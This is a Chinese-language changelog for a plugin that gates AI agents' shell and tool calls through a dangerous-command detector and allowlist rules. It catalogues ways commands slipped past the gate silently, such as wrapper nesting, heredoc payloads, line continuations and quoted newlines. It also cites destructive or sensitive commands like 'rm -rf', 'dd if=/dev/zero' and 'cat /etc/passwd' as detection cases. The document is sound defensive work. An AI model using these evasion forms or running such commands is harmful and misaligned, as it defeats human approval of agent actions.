  封顶仅 ≈3.6ms、12.4ms 底座是 0.7.14 就有的管线，且 fail-closed 上限有效）。
  冻结件本身不受影响：577/577、`# cancelled 0`，连跑两次一致。
- **顶层非对象配置的告警（终审 Minor-4 登记）**：`["deploy --force"]`（裸数组）、`null`、数字、字符串这类
  **顶层不是对象**的配置，当前语义是**静默不生效**（`hasKey` 为假 ⇒ 既不追加也不告警，内置三串照常生效）。
  本轮按复核方建议**只补文档**（README 降级表已加一行），**不改 lib**；"对这种形态也告警一次"列为待办。
- **`README.zh.md` 未同步（终审 Minor-3 登记）**：英文 `README.md` 已更新（配置降级表、
  `foldCase`/`scanDangerPatterns` 测试缝、共享配置三上限 + 同步发布条件、1025–4096 窄带覆盖变化），
  中文 README 里 `grep '危险命令|危险字样|danger-patterns|全文'` **全空** ⇒ 属既有翻译滞后，
  **本轮不翻译**，登记为待办（下次同步时以英文 README 为准逐段对齐）。

## [0.7.14] — 2026-10-06

**判定前加一层文本归一化**（用户裁定：保守策略），堵住两类「真机上会执行、却被判 `null` 静默放行」的跨行形态。

> 0.7.13（删掉载荷豁免层 + 形状归因改为「先内容、后形状」）是本段的前提，其说明见下一段；
> 两版均**未 commit、未部署**。

### Changed

- **新增 `normalizeCommandText`，在 `matchText` 里于切段之前跑**（两个入口
  `dangerousCommandMatch` / `dangerousExecuteMatch` 都经过它，递归进来的 `-c` 正文同样会跑）。
  **归一化规格（分隔 / 折空格 / 拼接 三类，穷举）**：

  | 形态 | 处理 |
  |---|---|
  | 行尾**未转义** `\` + 换行（含 CRLF、`\` 后带空格） | 去掉 `\` 与换行，**直接拼接**（不留空格，符合 shell 语义） |
  | 真实 `\n`、CRLF、裸 `\r` | **段分隔符**（切段，**不折成空格**；引号内也切、并重置引号状态） |
  | 文本里的**字面** `\n` / `\r`（两字符序列） | 同样按**段分隔符**处理（Python/Node 之类消费者里它就是真换行；折成空格＝把危险命令藏进同一段） |
  | 文本里的字面 `\t` | 折成**一个空格**（不切段） |
  | 其它连续空白（空格/TAB/残留 CR/LF） | 折叠成**一个空格** |
  | 奇数个 `\\`、转义空格 `\ ` | **不属续行族**，不要顺手改 |

  **只做文本层**：不解析 `-c` / `-Command` 这类 flag、不解释引号结构（用户明确不要那个复杂度）。
- **换行在引号内也切段**（`splitSubCommands`）：换行是 shell 的命令分隔符，
  `sh -c "true` ⏎ `rm -rf /tmp/x"`、`bash -c "echo hi` ⏎ `git push origin main"`、
  `pwsh -Command "x` ⏎ `npm publish"` 的第二行因此能独立判定，不需要按 flag 做任何解析。
  配套：比较用 token 归一（`unquoteToken`）会去掉切段后段尾可能出现的**落单引号**
  （`npm publish"` ⇒ `publish`），否则那条真命令会漏判。
- **换行不折成空格（安全方向，已报备）**：折成空格会抹平**行首/段首**语义 ——
  多行脚本（`git add -A` ⏎ `git commit -m x` ⏎ `git push origin main`）与逐行判定依赖的段首
  程序名会立刻从命中变 MISS，那是**变松**，与「变松必须 0」的硬约束直接冲突。
- **多遍兜底（不许变松）**：判定顺序为 ① 规范化文本 + 新口径切段 → ② **原文** + 新口径
  （仅在规范化真的改动了文本时）→ ③ 原文 + **旧引号口径**（仅在文本既有引号又有换行时）。
  三遍都只往「更容易命中」的方向加，任一遍命中即返回；普通输入只跑第一遍。
  **双读**（第 ②遍）是规范化的安全前提：`test \` ⏎ `-f x` 这类合并后段首不再是选项、而原文
  第二行本身命中的形态，靠它保住（代价是多弹一次，符合用户「宁可多弹」）。
  第 ③ 遍解决引号**跨行错配**：`sh -c "true` ⏎ `sh -c "true; rm -rf /tmp/x` 在旧口径下命中、
  只按新口径切会漏（自造 40 万条语料差分里这类共 28 条）。
- 版本 `0.7.13` → `0.7.14`（`package-lock.json` 的 `version` 字段同步，依赖树零变化）。

### 方向与代价（如实登记）

- **判定只变严，放行方向零变化**：与 0.7.13 的差分（**406,130** 条自造语料，含 CRLF、五种 tag
  写法、管道/进程替换/隐藏执行器、续行注入、多空白注入、字面 `\n`/`\t`、引号包法）＝
  **变松 0 条**、**变严 36,435 条**（A 类续行 14,285、空白/转义规避 17,688、B 类引号内换行 377、
  形状归因兜底 4,085），另有 **8,583 条归因变化**（判定都在拦，只是先命中的规则名不同）。
- **代价（用户裁定的取舍）**：跨行 / 转义 / 多空白写法的命令此后会**多弹一次**
  （宁可多弹，也不冒险漏掉真命令）。
- **不受影响（逐条有用例钉住）**：句中只是提到（`echo "note: never run rm -rf /tmp/x by hand"`、
  `git commit -m "fix: never git push --force"`）、`echo rm -rf /tmp/x`、`git log --grep "push"`、
  `npm run build"`、注释里的词仍判 `null`；本机真命令、引号内的命令、多行脚本逐行判定、
  `<<` 之前与 `EOF` 之后的命令、既有反放宽清单与三条不变量不变。

  > ⚠️ **本条里「句中只是提到 ⇒ 不弹」的口径已被 0.7.15 的用户裁定取代**（0.7.15 起"文本里出现
  > 危险字样就弹"）。保留本行只为记录 0.7.14 当时的语义，**不要按它读现行行为**。

## [0.7.13] — 2026-10-06

**去掉「heredoc 载荷行豁免」，并让形状判据在归因之前先求值内容规则**（独立终审 B-1/B-2 的修复）。

> 0.7.11（载荷剥离草案）与 0.7.12（载荷行豁免草案）**均未发布**：未 commit、未部署、未进入
> 任何已安装版本；本段是本版唯一的新增说明。另需澄清：本仓自 0.7.10 起对
> `git commit -q -F - <<'EOF'` 这类输入本就判 `null` —— 用户遇到的那次误报出自宿主的
> `wrapper-option-ambiguity` 规则，**不在本仓**，本仓从未有过那条误报。

### Changed

- **载荷行不再是特殊行**。0.7.12 草案按「命中的归因是不是形状规则」对 heredoc 载荷行放行；而
  `matchSegment` 在**包装跳数用尽**、**shell 展开深度用尽**这两条分支里会**直接返回形状规则、
  不再求值内容规则** ⇒ 载荷里的 `sudo×9 rm -rf /tmp/x`、`sh -c` 三层包 `rm -rf` 判 `null`，
  命中会话级工具名授权后**零弹框零留痕静默放行**（终审 E2E：7 条 SILENT_ALLOW）。本版把这一层
  豁免**整体删除**：内容规则与形状判据一样对**所有行**（含载荷行）生效。
- **归因顺序改为「先内容、后形状」**。上述两条分支在兜底返回形状规则之前，先对同一段的 token
  后缀求值内容规则（`contentRuleOf`，纯词法、无递归成本），命中即归因为内容规则：
  `sudo×9 rm -rf /tmp/x` 的留痕理由是 `rm -rf`（0.7.10 为 `wrapper-nesting`），
  `sudo×9 git push` ⇒ `git push`，`sudo×9 npm publish` ⇒ `npm publish`。
  **判定结果不变（照旧拦下），只是理由更准**；`wrapper-nesting` / `shell-nesting` 的保守语义与
  跳数/深度预算一字未改，内容规则不覆盖的形态（`sudo×9 dd if=/dev/zero of=/dev/disk2`）
  仍由形状规则兜底转人工。后缀求值带**窗口上限** `MAX_ATTRIBUTION_TOKENS = 256`（见下条）。
- **归因后缀求值的性能封顶（终审 Minor-1）**：从**每个** token 后缀起求值是 O(n²)，对抗性输入
  （`sudo ` 重复 10 万次 ≈ 500KB）会把单次判定从毫秒级推到秒级 —— 而危险门跑在授权决策的
  **关键路径**上。现在只回看**最后** `MAX_ATTRIBUTION_TOKENS`（256）个 token：上限内逐字不变
  （真实包装链从不超过几十个 token，普通输入零退化），超限时窗口变小**只会**让归因退回形状规则名
  （`wrapper-nesting` / `shell-nesting`），**不会**判 `null`、不会放行。实测 `sudo×100000 + ls`：
  修复前 33.8s ⇒ **36.4ms**（`sudo×32768`：2.69s ⇒ 12.3ms）。
  **归因**（终审 Minor-2 措辞收紧）：窗口消除的是 `contentRuleOf` 的 O(n²) **归因**成本；
  剩下的 ~36–42ms 是 500KB 输入的**常规成本** —— `tokenizeSegment` 分词 + `unwrapTransparentWrappers`
  剥壳，与归因窗口无关（同一输入在 0.7.13 走形状分支也要这个量级）。
- **唯一保留的语法豁免是 heredoc 终止行**：整行恰好是某个已开启 heredoc 的 tag 的行不是命令
  （`heredocTerminatorLines` + `blankOutLines`）。终止行是单 token，对现有 7 条规则**可证明无
  观测差异**（内容规则需要「程序名 + 动词/开关」，形状规则需要预算用尽后仍有 token 或 `-c`
  正文），保留它是为了语法正确与 **CRLF 文本**（`<<'EOF'\r\n…EOF` 的行尾 `\r` 现在按 `\r?`
  处理）；它**没有**、也不声称有安全上的牙 —— 方向只能是多弹不会少弹。识别预算
  `MAX_HEREDOC_OPS = 64` 与归因窗口 `MAX_ATTRIBUTION_TOKENS = 256` 都用**字面量断言**钉住
  （改动数值必须显式改断言，防止测试用常量自算期望值把改动放成绿灯）。
- **删除的装置（全仓 0 引用后删除）**：`SHAPE_RULES`、`payloadLineMask`、`segmentIsPayload`、
  `splitSegments`、`lineStartsOf`、`lineIndexOf` 及其导出；`splitSubCommands` 还原为 0.7.10 版。
  判定流程回到 `matchText` ⇒ `splitSubCommands` ⇒ `matchSegment`。

### 行为净变化（相对已发布的 0.7.10，逐条实测）

| 形态 | 0.7.10 | 0.7.13 | 方向 |
|---|---|---|---|
| `sudo`/`command`/`env`/`nohup`/`nice` ×9+ 后接 `rm -rf /tmp/x`（裸形态或写在载荷里） | `wrapper-nesting` | `rm -rf` | 都拦，理由更准（850 条） |
| 同上后接 `git push origin main` | `wrapper-nesting` | `git push` | 都拦，理由更准（110 条） |
| 同上后接 `npm publish` | `wrapper-nesting` | `npm publish` | 都拦，理由更准（110 条） |
| 三层 `sh -c 'sh -c "…"'` 包 `rm -rf`（裸形态） | `shell-nesting` | `rm -rf` | 都拦，理由更准（110 条） |
| `sudo×9 dd if=/dev/zero of=/dev/disk2`（内容规则不覆盖） | `wrapper-nesting` | `wrapper-nesting` | 无变化 |
| 三层 `sh -c` 包 `ls /x` | `shell-nesting` | `shell-nesting` | 无变化 |
| 普通说明文本载荷、`<<` 识别守卫（引号/注释/算术/`<<<`/`\<<`/tag 形态）、终止行各形态 | `null` | `null` | 无变化 |
| **裸 CR**（行内 `\r` 当分隔符，非 CRLF；例如 `cat <<'EOF'\nsh -c 'sh -c "\rsh -c "\nEOF`） | `null` | `shell-nesting` | **变严（多弹）**，方向安全 |
| 4292 条自造语料差分（含 CRLF、五种 tag 写法、管道/进程替换/隐藏执行器、裸 CR 家族） | — | — | **变松 0 · 变严 1（裸 CR）· 归因变化 1070** |

**方向说明（口径不含糊）**：本版**放行方向零变化（变松 0 条）**；判定变化只有两类，都是保守方向：
① 上表「裸 CR」一类 —— 终审 12 万条语料实测 **76 条**（本仓 4292 条语料 1 条，即上表样例逐字
复现）：裸 `\r`（不是 CRLF）使**输入文本被重新切分**，同版本对两段文本直调行为一致，属「输入变了」
而非版本放宽，方向是**多弹**；
② 形状归因在预算用尽时改为「先内容、后形状」——**判定不变、规则名更准**（1070 条，全部仍在拦）。

**代价（0.7.10 起既有行为，如实登记）**：载荷正文里**真的写出**危险命令字样（提交信息/文档
正文描述 `git push`、`rm -rf`）会**多弹一次** —— 载荷不是免检区。

**不受影响（逐条有用例钉住）**：本机真命令、引号内的命令、`sh -c` 正文、管道两端、透明包装词
（`sudo`/`env`/`nohup`…）、`<<` 之前那条命令本身、`<<` 同行尾部的后续命令、`EOF` 之后的命令、
既有反放宽清单与三条不变量。

## [0.7.10] — 2026-10-06

安全收口版：修掉一处**已复现的授权放大**（用户声明被拒的目录 ⇒ 旧逻辑退化成
「整个工具跨任意路径授权」），并把既有的六条授权语义用测试钉死。**未新增授权档位、
未放宽任何放行条件**——放行侧（危险命令门、工具档判定在路径之前、`cwdOk` 约束、
`product` 进键、`permId` FIFO、user-allowlist 落盘语义）逐字未动。

### Fixed

- **`planGrantWrites` 新增第四条出口 `mode: 'none'`（新分支 `lib/permission-rules.js:379-383`；
  该函数的 JSDoc 起于 `:337`）**。
  改前判定只看 `declared.length`：声明集为空就一律退到 `tools` 出口 ⇒ 落
  `<product>:<toolName>` 工具档。危害链（已复现）：用户在弹框里声明 `./x.txt`
  （非绝对路径**被服务端丢弃**）⇒ `declared` 为空 ⇒ 旧逻辑落 `qoder:read`/`qoder:bash`
  工具档 ⇒ 用户以为只授权了一个目录，实际拿到**整个工具跨任意路径**的授权 ⇒ 随后
  `cat /etc/passwd` **allow、零弹窗**。
  改后条件：`check.given === true && check.declared.length === 0 && check.dropped.length > 0`
  ⇒ **路径档与工具档都不写**（`paths: []`、`toolKey: null`），仅放行/询问本次，并把
  `dropped`（原文 + 丢弃原因）如实带回调用方。
  - **只有客户端明确回传空 `paths: []`（用户逐行删空）才走既有 `tools` 出口**——判据是
    「给了、声明集为空、且**没有任何条目被丢弃**」，这条语义一字未改（由
    `test/permission-handler-wiring.test.js` 的对照用例「空 `paths: []` ⇒ 仍走 tools 档」钉住）。
    同理，回传 `['  ']`（一条空白）算「声明了东西但被丢弃」⇒ `none`。
  - 接线（`lib/index.js`）：`writePathTier`/`writeToolTier` 两个布尔量从否定式
    （`mode !== 'tools'` / `mode !== 'paths'`）改为**肯定式**
    （`mode === 'legacy' || mode === 'paths'` / `mode === 'legacy' || mode === 'tools'`）
    ——旧写法会让新的 `none` 出口同时落进两条写入分支，正是要收口的那个放大。
    `allow-session` 走 `mode === 'none'` 专属分支（`allowed-once`，两档都不写）；
    `allow-always` 下 `diskRule = null`（既不落路径档也不落工具档，outcome
    `granted-once-fallback`——**该 outcome 取值 0.7.9 既有**，本版只是多了一条走到它的
    原因，不是新取值）。**决议事件**（`product-subagents/permission-resolved`）
    在 `none` 档**且用户选择放行时**（正枚举 `allow-once`/`allow-session`/`allow-always`）额外带三个**增量**键——`grantTier: 'none'`、
    `grantReason: '用户声明的路径一条都没通过服务端校验 ⇒ 路径档与工具档一律未写（仅放行本次）'`、
    `grantDropped: [{reason, value}…]`——既有键（`childId`/`product`/`permId`/`categoryKey`/`at`/`outcome`）
    一个都没改；两处日志也都带**被丢弃的原文与原因**（例如 `非绝对路径(./x.txt)`），
    用户必须看得出「路径被拒、所以什么都没记住」，不得静默
    （会话档：`档位=none（…）` + `一条都没通过服务端校验（丢弃 N 条：…）`；
    落盘档：`总是允许落盘失败(…一条都没通过服务端校验（丢弃 N 条：…）⇒ 路径档与工具档一律不落盘)`）。
    - **边界（终审 M-1 修复）**：三个增量键最初按 `plan.mode === 'none'` **无条件**附加，
      不分按钮 ⇒ 用户点「拒绝」时载荷也带 `grantReason: '…（**仅放行本次**）'`——请求
      根本没被放行，是与事实相反的文案（兄弟仓正在给它写渲染逻辑，属定时炸弹）。
      现在改为**与同文件 `:683` 同形的正枚举**：`plan.mode === 'none' && (button === 'allow-once'
      || button === 'allow-session' || button === 'allow-always')`——只有明确枚举的三个放行取值才带键，
      **`deny` 与任何未知取值一律回老形状 `{ outcome }`，一个增量键都不带**（终审 N-B：否定式
      `button !== 'deny'` 与 `:683` 的判定在「未知取值」上语义相反，今天不可达但下次加第 5 个
      answer 取值会静默失配），由新用例
      「边界（终审 M-1）：none 档 + 用户**拒绝** ⇒ 决议载荷不得带放行语义的增量键」钉死
      （含放行侧对照：同一形状点 `allow-once` 时才带键且 reason 含「仅放行本次」）；
      **双向变异验证**（`MUT8a` 放宽成恒真 / `MUT8b` 收窄成只认 `allow-once`）都能把用例
      打红，读数见下表第 ⑦ 行。
  - `planGrantWrites` 的 JSDoc 出口清单与说明同步改为**四条**（含 `none` 的语义与
    「为什么不得代偿」）；`validateDeclaredPaths` 的 JSDoc（`lib/permission-rules.js:288`）
    原本仍写着被本版废除的旧契约「全被丢弃 ⇒ 与 `[]` 同义（只写工具档）」，一并改为
    与新语义一致（终审 M-2）。
  - 顺手清掉一处本版引入的死码（终审 m-3）：`lib/index.js:528` 的兜底对象恢复为
    0.7.9 既有的单值 `reason: 'plan-tools-only'`——`mode === 'none'` 时 `stored.reason`
    从不被读取（none 有自己的打印分支），原先新增的 `'plan-none-no-tier'` 是不可达字符串。
- 旧行为被钉死的用例改掉三处（改前/改后原文见下节「断言变更表」）：
  `test/permission-handler-wiring.test.js:1778`「全非法 ⇒ 与 [] 同义（落工具档）」、
  `test/permission-rules.test.js:385`「全非法 ⇒ 走出口三但保留丢弃记录」、
  `test/permission-rules.test.js:400`「只有三条出口」的不变式集合。

### 显式设计决定：**不新增「越权档」**（用户已拍板，本版实现即此语义）

`{kind:'other', title:'external_directory', locations:[…]}` 这类**整条请求没有任何工具
身份**（无 `name`/`toolName`/`_meta`）的越权请求 ⇒ `resolveToolName` 返回 `null` ⇒
**维持现状：仍然弹窗、不写任何授权键**。本版**不**为它新增任何「越权档/路径范围档」等
新档位，也不把 `external_directory` 这类权限范围 slug 提升为可写入的授权键。

理由（既有行为已覆盖真实风险面）：当**真实工具名可用**时，越权请求早已被**工具档**
覆盖（`_meta.qoder.toolName="Bash"` ⇒ `qoder:bash` ⇒ 同会话同名工具自动放行，见不变式①）；
仅当整条请求里**没有任何工具身份**时，服务端才无法判断"这是哪个工具在越权"，此时保持
询问是唯一安全的形态——因为把 `external_directory` 写成授权键等于「任意工作区外路径
放行」（0.7.7 的静默放行缺陷，0.7.8 已修）。本版把这条语义用不变式②钉死：
opencode/deveco 载荷形态 ⇒ 仍弹窗、`toolGrants` 与路径规则一笔不写，且换另一条外部
路径**必须重新询问**。

### 新增不变式用例（`test/permission-handler-wiring.test.js` 的
`describe('v0.7.10 授权不变式（六条 + 终审 M-1 边界）')`，每条都做过「改回旧行为 ⇒ 必须转红」验证）

| # | 不变式 | 用例名 | 变异点（改回旧行为） | 实测读数（变异→恢复） |
|---|--------|--------|----------------------|-----------|
| ① | 工具档命中 + 真实工具名的越权请求 ⇒ 自动放行 | `不变式①：工具档命中 + 真实工具名的越权请求 ⇒ 自动放行（既有行为，钉死）` | `lib/permission-rules.js` `ruleCoversRequest` 的工具档判定 `if (cwdOk && Array.isArray(r.tools) …)` → `if (false && …)` | 转红 `exit=1 #tests 2 #pass 1 #fail 1`（`不变式①` 失败）→ 恢复后 `2/2/0` |
| ② | 整条请求无工具身份 ⇒ 仍弹窗且不写授权键 | `不变式②：整条请求没有任何工具身份 ⇒ 仍弹窗且不写任何授权键（显式设计决定，不新增越权档）` | `lib/permission-state.js` `resolveToolName` 的 title 分支三重过滤整条去掉（`if (titleSlug)`，恢复 0.7.7「title 即工具名」） | 转红 `exit=1 #tests 2 #pass 0 #fail 2`（`不变式②` 与既有 `不变式②③` 双双失败）→ 恢复后 `2/2/0` |
| ③ | 危险命令 + 工具档命中 ⇒ 仍弹 | `不变式③：危险命令 + 工具档命中 ⇒ 仍弹（危险门先于一切规则）` | `lib/index.js` 危险门 `const danger = dangerousExecuteMatch(toolCall)` → `const danger = null` | 转红 `exit=1 #tests 1 #pass 0 #fail 1` → 恢复后 `1/1/0` |
| ④ | 跨 product ⇒ 不互相放行 | `不变式④：跨 product ⇒ 工具档不互相放行` | `lib/permission-rules.js` `toolGrantKey` 忽略 product 前缀（`return t`） | 转红 `exit=1 #tests 1 #pass 0 #fail 1` → 恢复后 `1/1/0` |
| ⑤ | cwd 不匹配 ⇒ 不放行 | `不变式⑤：cwd 不匹配 ⇒ 工具档不放行` | `lib/permission-rules.js` `ruleCoversRequest` 的 `const cwdOk = !r.cwd \|\| sameCwd(…)` → `const cwdOk = true` | 转红 `exit=1 #tests 1 #pass 0 #fail 1` → 恢复后 `1/1/0` |
| ⑥ | 声明了非空路径但全被丢弃 ⇒ `mode:'none'`、不写任何档 | `不变式⑥：声明了非空路径但全被丢弃（./x.txt 复现形态）⇒ 两档都不写，随后的 cat /etc/passwd 仍弹` | `lib/permission-rules.js` `planGrantWrites` 的 `none` 分支条件加 `false &&`（恢复「declared 为空 ⇒ tools」） | 转红 `exit=1 #tests 2 #pass 1 #fail 1`（`不变式⑥` 失败）→ 恢复后 `2/2/0` |
| ⑦ | （终审 M-1 边界）`none` 档 + **拒绝** ⇒ 决议载荷不带放行语义的增量键 | `边界（终审 M-1）：none 档 + 用户**拒绝** ⇒ 决议载荷不得带放行语义的增量键` | `lib/index.js` `emitResolved(plan.mode === 'none' && (button === 'allow-once' \|\| button === 'allow-session' \|\| button === 'allow-always')` **双向**变异：`MUT8a` **放宽**成恒真（`plan.mode === 'none'`）、`MUT8b` **收窄**成 `plan.mode === 'none' && button === 'allow-once'` | 双向都转红（整文件 104 例）：`MUT8a` ⇒ `not ok 边界（终审 M-1）…`（deny 载荷里 `grantTier` 泄漏成 `'none'`）`exit=1 #tests 104 #pass 103 #fail 1`；`MUT8b` ⇒ `not ok 不变式⑥…`（`allow-session` 不再带 `grantTier: 'none'`）`exit=1 #tests 104 #pass 103 #fail 1`；两次恢复后 md5 均回到交付字节、`grep MUT8` 残留 0 |

（变异-恢复纪律：变异前先把原文件 md5 记到**独立**文件（`/tmp/psub-0710-mut/baseline-files.md5`），
`cp -p` 出 pristine 副本后才改原文件；每次恢复后除 `cmp` 外再核对 md5 等于那份独立基线记录、
并 `grep` 变异标记为 0，避免「pristine 副本被污染 ⇒ 假绿」。七轮（含终审 M-1 边界那轮）
跑完后终检：`lib/permission-rules.js` / `lib/index.js` / `lib/permission-state.js` /
两个测试文件的 md5 与独立基线**逐字节一致**，变异标记残留 0 处。终审 N-B 整改后，
第 ⑦ 条又按**双向**（放宽 `MUT8a` / 收窄 `MUT8b`）在新字节上复跑一次，两次都转红、
两次都恢复到交付字节（独立基线 `/tmp/psub-0710-mut2/baseline-files.md5`）。）

### 测试与断言变更

- 全量：`npm test` → `# tests 514 / # suites 74 / # pass 514 / # fail 0 / # cancelled 0 / # skipped 0 / # todo 0`
  （0.7.9 基线 504/504/0，本版净增 10 条）；`npm run lint` → `lint ok: 56 files`。
- 断言变更表（改前 → 改后，逐条）：
  1. `test/permission-handler-wiring.test.js` 「全非法 ⇒ 与 [] 同义（落工具档），且仍打丢弃留痕」
     → 「v0.7.10 收口：声明集非空但全被丢弃 ⇒ 两档都不写（工具档绝不代偿），且如实回传丢弃原因」。
     改前断言 `toolRules(...).map(r => r.tools)` 为 `[['bash']]`、日志 `档位=tools 来源=用户给定空集`；
     改后断言 `rules.toolGrantSize(...) === 0`、`toolRules(...)` 为空、outcome `allowed-once`、
     日志 `档位=none（用户声明的路径一条都没通过服务端校验 ⇒ 路径档与工具档一律不写，仅放行/询问本次）`
     + 丢弃原因逐条（`根目录(/)`、`非绝对路径(rel)`、`空字符串()`），并新增「换任意路径必须重新弹窗」。
     理由：旧断言把**放大行为**钉成了期望值。
  2. `test/permission-rules.test.js` 「全非法 ⇒ 走出口三但保留丢弃记录」（`mode === 'tools'`、
     `toolKey === 'qoder:bash'`）→ 「出口四 none（v0.7.10 收口）」（`mode === 'none'`、
     `toolKey === null`、`paths === []`、`dropped` 原因逐条）。理由同上。
  3. `test/permission-rules.test.js` 互斥不变式集合 `['legacy','paths','tools']` →
     `['legacy','paths','tools','none']`，并补 `none` 档「两档皆空」断言；describe 名
     「只有三条出口」→「只有四条出口」。纯扩容，无既有断言被削弱。
  4. `test/permission-rules.test.js` `validateDeclaredPaths` 用例**标题**（非断言）：
     「调用方据此走工具档」→「调用方据此走 v0.7.10 的 none 出口」。
  5. 新增对照用例「客户端明确回传空 `paths: []` ⇒ 仍走 tools 档（既有语义不变）」与
     「`allow-always` + 全被丢弃 ⇒ 会话档与落盘档都不写」，保证「用户逐行删空」这条
     既有语义没被本轮收口误伤。
  6. 终审轮补充（**无既有断言被改**，仅新增/改注释）：
     - 新增 `边界（终审 M-1）：none 档 + 用户**拒绝** ⇒ 决议载荷不得带放行语义的增量键`
       （deny 侧：三个增量键全部 `undefined` 且载荷不含「仅放行本次」；放行侧对照：
       `allow-once` 仍带 `grantTier:'none'` 且 reason 含「仅放行本次」）。
     - `test/permission-rules.test.js` 文件头注释「三条出口互斥且只有三条」→「四条出口
       互斥且只有四条（`legacy`/`paths`/`tools`/v0.7.10 新增的 `none`）」（终审 m-1，注释非断言）。
     - `lib/permission-rules.js:288` `validateDeclaredPaths` 的 JSDoc 删掉旧契约
       「全被丢弃 ⇒ 与 `[]` 同义（只写工具档）」，改为指向 `planGrantWrites` 的新语义（终审 M-2）。
- 落盘面一律用注入替身 / `mkdtempSync` 临时目录，**不碰真实 `~/.dsh`**；未部署、未 commit。

### 未做 / 未验证（本轮明确不做）

- `lib/permission-state.js` 的 `isToolNameSlug` 仍是**无调用点的死代码**（本轮不动，
  仅记录；清理它会改公开导出面，需要单独一轮裁定）。
- 未在真实 ACP 产品会话上做端到端实机验证（本轮禁止起产品会话/禁止部署）；
  全部结论来自生产源码切片执行的接线测试 + 纯函数测试。
- 未验证 DSH 宿主升级后的 `approval.request` 契约变化（与本版无关）。
- **已知的将来硬化项（终审 m-2：判定「不是新漏洞」，本轮不改）**：非数组形态的 `paths`
  （如字符串/数字/对象）在 `validateDeclaredPaths` 里 `given=false` ⇒ 走 `legacy` 出口
  （自动分析 + 工具档同写），与「老客户端不发 `paths`」同一条路。终审判定这**不是本版
  引入的新漏洞**：老客户端本来就可以省略 `paths` 拿到 legacy，脏载荷并未获得任何新能力；
  且真实客户端只在 `Array.isArray(paths)` 时才带该键。仅作为将来的硬化项记录（若要收口，
  应把「给了但不是数组」与「没给」区分开，属公开契约变更，需单独一轮裁定）。
### 规则语义（读侧）：手写 `allowlist.json` 时到底放行了什么

**纯文档补充**（本节不改变任何一行判定逻辑；下面每一条都在本地按 `file:line` 对着源码复核过，
引用的是 HEAD `3960048` + 本版工作区改动的字节）。说的是**读侧**语义——手改落盘文件
（`~/.dsh/data/dsh-plugin-product-subagents/allowlist.json`）时按它理解，不要按「看起来应该更窄」的直觉理解。
本节的文字**不在**已构建的 `~/.dsh/packages/dsh-plugin-product-subagents-0.7.10.tgz` 里，随下次发版进入发布包。

1. **`tools` 与 `paths` 是「或」（并集），不是收窄。** 一条规则里两者是**两个独立**的放行维度，
   判定顺序**先 `tools` 后 `paths`**（`lib/permission-rules.js:213-225`；顺序说明见 `:199-201`）：
   `tools` 命中就**立刻返回**（`lib/permission-rules.js:216-218`，`return { hit: true, via: 'tools', … }` 在 `:217`），
   **完全不看 `paths`**——该工具在该 `cwd` 下**任意路径**都放行；只有 `tools` 不命中才回落到 `paths` 分支，
   按目录子树判（`lib/permission-rules.js:221-225`）。⇒ 手写一条**两个字段都非空**的规则 =
   **两者并集，比任一单独都更宽**；它不是「这个工具只在这些路径里放行」。
2. **「`paths` / `tools` 二选一」是写入侧的构造约定，不是读侧的保证。** 写入侧只有一个判定点
   `planGrantWrites`（`lib/permission-rules.js:369-388`，出口清单与理由见 JSDoc `:337-368`），落盘点
   `lib/index.js:599-608` 每个分支**只落一个字段**：`none` ⇒ 一个都不落（`:599-600`）；
   `tools` ⇒ `tools: [plan.toolKey]`（`:601-604`）；`legacy` / `paths` ⇒ `paths: plan.paths`（`:605-608`）。
   但读侧**不校验互斥**：`readUserAllowlist` 只要求「`paths` **或** `tools` 至少一个非空」
   （`lib/user-allowlist.js:62-64`），`appendUserRule` 只在**两者全空**时拒绝
   （`lib/user-allowlist.js:85`）。⇒ 手改文件时「两个都非空」**完全合法**（会被正常读入），
   并按第 1 条的并集语义生效。
3. **`cwd` 是整条规则的前门，`tools` 也救不回来。** 三条分支（`tools` / `paths` / `categories`）共用同一个前门
   `const cwdOk = !r.cwd || sameCwd(r.cwd, req.cwd, fsImpl)`（`lib/permission-rules.js:213`；用量见
   `:214` / `:221` / `:226`）。`sameCwd`（`lib/permission-rules.js:192-197`）是两侧各自
   `resolveRealPath` 之后的**字符串全等**（同一目录的不同写法 / 软链入口不算两个项目；任一侧解析不出即 false）。
   `cwd` 不匹配 ⇒ **整条规则失效**，`tools` 命中也不放行。规则**不写** `cwd` 才按通配（前门恒真）。
4. **`product` 只隔离 `tools` 档，不隔离 `paths` 档（不对称，最容易被误解）。** `tools` 分支的命中键由
   `toolGrantKey(req.product, req.toolName)` 现算（`lib/permission-rules.js:215`），与规则侧
   `compileRuleTools(r.tools, r.product)` 比对（`:216`）；规则里的**裸名**靠规则自带的 `r.product` 补前缀
   （`lib/permission-rules.js:169-189`，补前缀在 `:185`），补不出前缀的裸名被丢弃而不是匹配所有产品。
   而 `paths` 分支（`lib/permission-rules.js:220-225`）**从头到尾不引用 `product`**（`baseDir` 只取
   `r.cwd || req.cwd`）。⇒ **同一 `cwd` 下，别的 product 授权过的目录子树，也会放行本 product 对该子树的请求**；
   路径档里没有任何按 product 收窄的手段（要按产品隔离只能用 `tools` 档）。
5. **`paths` 里放文件路径 = 只放行该文件本身。** `compileRulePath`（`lib/permission-rules.js:97-121`）把每个条目编译成
   `{ value, kind: 'dir' | 'file' }`，判序是**显式目录写法**（`/a/b/`、`/a/b/**`、`/a/b/*`，`:104-110`）>
   **磁盘真相**（`statSync`，`:113-115`）> **字面启发式**（basename 无扩展名按目录，`:116`）。
   匹配在 `pathMatchesClause`（`lib/permission-rules.js:131-137`）：先字符串全等，再
   `if (clause.kind !== 'dir') return false`（`:134`）。⇒ 文件条目**不会**连父目录（也不会连兄弟文件）
   一起放行；父目录若需要，必须**被单独列进 `paths`**。
6. **`note` / `grantedAt` 是纯元数据，不参与任何判定。** `ruleCoversRequest` 只读
   `cwd` / `tools` / `paths` / `categories`（`product` 仅经第 4 条的键间接参与），见
   `lib/permission-rules.js:205-233`；写入侧的去重签名也只含 `cwd` / `paths` / `tools`
   （`lib/user-allowlist.js:86`，两侧列表排序后比较）。⇒ 改 `note` 不改变放行、也不影响去重
   （同签名仍会合并成一条）；`grantedAt` 只在幂等合并时被刷新（`lib/user-allowlist.js:88-91`）。

> 一句话总结（读侧）：**`cwd` 是前门（不匹配 ⇒ 整条失效，`tools` 也救不回来）→ `tools` 命中即「该 cwd 下任意路径」
> 放行（按 product 隔离）→ 否则按 `paths` 逐条目判子树（文件条目只放行自身、不放父目录；不按 product 隔离）。**


## [0.7.9] — 2026-10-06

真根因修复：qoder 的**真实工具名不在 `name`/`toolName`/`title` 任何一个里，而在
`toolCall._meta.qoder.toolName`**。0.7.8 的 L1 解析读不到它，于是 qoder 全部请求都
